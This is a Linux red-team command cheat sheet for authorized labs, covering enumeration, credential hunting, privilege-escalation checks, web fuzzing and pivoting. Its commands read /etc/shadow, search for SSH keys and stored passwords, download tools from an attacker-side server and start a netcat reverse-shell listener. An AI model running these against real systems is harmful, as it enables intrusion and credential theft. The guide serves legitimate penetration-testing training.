# Linux Red Team Commands

Commands a penetration tester uses on Linux during an **authorized** engagement or lab
(for example a practice VM, TryHackMe, Hack The Box, or OverTheWire).

> Run these only in a lab or in an approved scope. Almost everything here leaves traces in
> logs; that is exactly what the blue team needs to learn from.

Shell used: **bash**. Most commands work the same on Debian/Ubuntu, RHEL/Fedora, and Kali.

---

## 1. Know where you are

### `id`
- **What it does:** Shows your user ID (UID), primary group (GID), and all groups.
- **Use case:** First command on a shell: "Am I root? What groups am I in?"
- **Example:** `id`
- **Explain:** `uid=0(root)` means root. Membership in `docker`, `lxd`, or `disk` is an escalation path.

### `whoami` and `hostname`
- **Example:** `whoami; hostname`
- **Explain:** `;` runs commands one after another. Shows user and machine name.

### `uname -a` and `cat /etc/os-release`
- **What it does:** Kernel version and distribution name/version.
- **Use case:** Match the kernel to known local privilege escalation CVEs.
- **Example:** `uname -a && cat /etc/os-release`
- **Explain:** `&&` runs the second command only if the first succeeds. Old kernels (for example 4.x with known
  CVEs) are a common finding.

### Environment and PATH
- **Example:** `env | sort`
- **Explain:** Shows environment variables. Look for passwords, API keys, or writable directories in `PATH`.

---

## 2. Users and credentials

### Local users with a login shell
- **Example:** `grep -vE "nologin|false" /etc/passwd`
- **Explain:** `-v` inverts the match, so this shows accounts that can log in interactively.

### UID 0 accounts (should only be root)
- **Example:** `awk -F: '($3 == 0) {print $1}' /etc/passwd`
- **Explain:** `-F:` uses colon as the field separator. The third field is the UID. Any name other than `root` with UID 0
  is a backdoor.

### Password hashes (only readable as root - LAB)
- **Example:** `sudo cat /etc/shadow`
- **Explain:** Holds password hashes. In reports, state that hashes were readable and by whom; do not paste them.

### Sudo rights - the most common escalation check
- **Example:** `sudo -l`
- **Explain:** Lists commands you can run as root without a password. Entries like `NOPASSWD: /usr/bin/vim` or
  `(ALL) NOPASSWD: ALL` are critical findings. Check each binary on GTFOBins.

### SSH keys and authorized keys
- **Example:** `find / -name "authorized_keys" 2>/dev/null` and `find / -name "id_rsa" 2>/dev/null`
- **Explain:** `2>/dev/null` hides permission-denied errors. Private keys left readable in home folders are findings.

### Bash history (often contains typed passwords)
- **Example:** `cat ~/.bash_history` and `grep -ri "password" /home 2>/dev/null`
- **Explain:** `-r` recursive, `-i` ignore case. Credentials typed on the command line end up in history files.

---

## 3. Processes, services, and cron

### Running processes as a tree
- **Example:** `ps auxf`
- **Explain:** `a` all users, `u` user-oriented columns, `x` include processes without a terminal, `f` tree view.

### Processes running as root with arguments
- **Example:** `ps -eo user,pid,cmd | grep "^root"`
- **Explain:** Root processes that read config or scripts from writable locations can be hijacked.

### Cron jobs (system and user)
- **Example:** `crontab -l; cat /etc/crontab; ls -la /etc/cron.d/`
- **Explain:** Scheduled jobs run as root in many cases. If a root job calls a script you can write to, that is an escalation path.

### Systemd timers and services
- **Example:** `systemctl list-timers --all` and `systemctl list-unit-files --type=service --state=enabled`
- **Explain:** Timers are the modern cron. Check enabled services for writable `ExecStart=` files.

---

## 4. Files and permissions (escalation hunting)

### SUID binaries (run with owner's rights)
- **Example:** `find / -perm -4000 -type f 2>/dev/null`
- **Explain:** `-perm -4000` finds files with the SetUID bit. Standard ones (`passwd`, `sudo`, `mount`) are normal.
  Unusual ones (`vim`, `find`, `python`) can be abused. Check GTFOBins.

### Writable files and folders
- **Example:** `find / -writable -type f 2>/dev/null | grep -v -e "^/proc" -e "^/sys" -e "^/dev" | head -50`
- **Explain:** Lists writable files, excluding virtual file systems. Writable scripts run by root are critical.

### World-writable directories without sticky bit
- **Example:** `find / -xdev -type d -perm -0002 ! -perm -1000 2>/dev/null`
- **Explain:** `-0002` = others can write. `! -perm -1000` = no sticky bit. Anyone can delete files in these.

### Linux capabilities (a quieter alternative to SUID)
- **Example:** `getcap -r / 2>/dev/null`
- **Explain:** Lists binaries with extra capabilities such as `cap_setuid+ep`. A capability on an
  interpreter (python, perl) can give root.

### Config files with secrets
- **Example:** `grep -rIiE "password|passwd|secret|api_key" /etc /var/www /opt 2>/dev/null | head -50`
- **Explain:** `-r` recursive, `-I` skip binary files, `-i` ignore case, `-E` extended regex.

### Mounted file systems and NFS exports
- **Example:** `mount | column -t` and `cat /etc/exports`
- **Explain:** `no_root_squash` in `/etc/exports` lets a root user on a client be root on the share - a known escalation.

---

## 5. Network enumeration

### Interfaces and IP addresses
- **Example:** `ip -br a`
- **Explain:** `-br` brief output. Multiple interfaces (dual-homed host) mean you can pivot.

### Listening services
- **Example:** `ss -tulpn`
- **Explain:** Services bound to `127.0.0.1` are only local. Reach them through an SSH tunnel for testing (in scope):
  `ssh -L 8080:127.0.0.1:8080 user@target` forwards your local port 8080 to the target's internal port 8080.

### Internal network sweep from a foothold
- **Example:** `for i in $(seq 1 254); do ping -c1 -W1 10.0.0.$i >/dev/null && echo "10.0.0.$i up"; done`
- **Explain:** `seq 1 254` generates numbers; each host gets one ping with a 1-second timeout. Slow but needs no tools.
  Prefer `nmap -sn` if installed.

### Active Directory integration check (if the Linux box is joined)
- **Example:** `realm list` and `cat /etc/sssd/sssd.conf`
- **Explain:** Shows if the host is joined to a domain via SSSD or Samba, which may expose domain credentials in cache.

---

## 6. Web application recon (in scope only)

### Directory and file brute force with gobuster
- **Example:** `gobuster dir -u http://10.0.0.15/ -w /usr/share/wordlists/dirb/common.txt -t 20`
- **Explain:** `dir` mode finds hidden paths using a wordlist. `-t 20` uses 20 threads. Keep threads low on production.

### Fast fuzzing with ffuf
- **Example:** `ffuf -u http://10.0.0.15/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301`
- **Explain:** `FUZZ` is replaced by each word. `-mc` shows only matching status codes (200 and 301 here).

### Quick web vulnerability scan (LAB or authorized)
- **Example:** `nikto -h http://10.0.0.15`
- **Explain:** Checks for dangerous files, old server versions, and misconfigurations. Noisy; logged by web servers.

### Robots and sitemap
- **Example:** `curl -s http://10.0.0.15/robots.txt`
- **Explain:** `-s` silent. `robots.txt` often lists paths the owner wants hidden - a good place to look.

---

## 7. Exploit research

### Search the local Exploit-DB copy
- **Example:** `searchsploit apache 2.4.49`
- **Explain:** Searches exploit-db for a software name and version (Kali). Always read the exploit before running it.

### Automated local privilege escalation checklist (LAB)
- **Example:** `./linpeas.sh | tee linpeas-output.txt`
- **Explain:** `linpeas` (PEASS-ng) runs many checks and colour-codes risky findings. `tee` shows output and saves it.
  Its output is noisy; read the highlighted (red/yellow) lines first.

---

## 8. Shells, file transfer, and pivoting (LAB ONLY)

### Upload/download with a simple web server
- **Attacker side:** `python3 -m http.server 8000`
- **Target side:** `curl -O http://10.0.0.5:8000/tool.sh`
- **Explain:** Starts a file server in the current folder. Target downloads with `curl -O` (keeps the file name).

### Reverse shell listener (LAB ONLY)
- **Example:** `nc -lvnp 4444`
- **Explain:** Waits for a connection from a lab target on port 4444. Only use on your own lab machines.

### Stabilise a basic shell (after a lab connection)
- **Example:** `python3 -c 'import pty; pty.spawn("/bin/bash")'`
- **Explain:** Turns a raw shell into an interactive one so `su`, `sudo`, and arrow keys work.

### SSH tunnel to reach an internal service (pivot)
- **Example:** `ssh -L 3306:10.10.0.20:3306 user@jump.lab.local`
- **Explain:** Forwards your local port 3306 through the jump host to the internal database at 10.10.0.20.

---

## 9. Cleanup and reporting (red team ethics)

- Never delete logs or change system files outside the agreed scope. Clearing logs is a crime in a real engagement.
- Note every change you made (for example a test file you created) and remove it at the end, then record that you did.
- Record: **command, timestamp, host, output snippet, impact, fix**.
- Example fix text: *"Remove `NOPASSWD` for `/usr/bin/vim` in sudoers; use `visudo` to edit."*
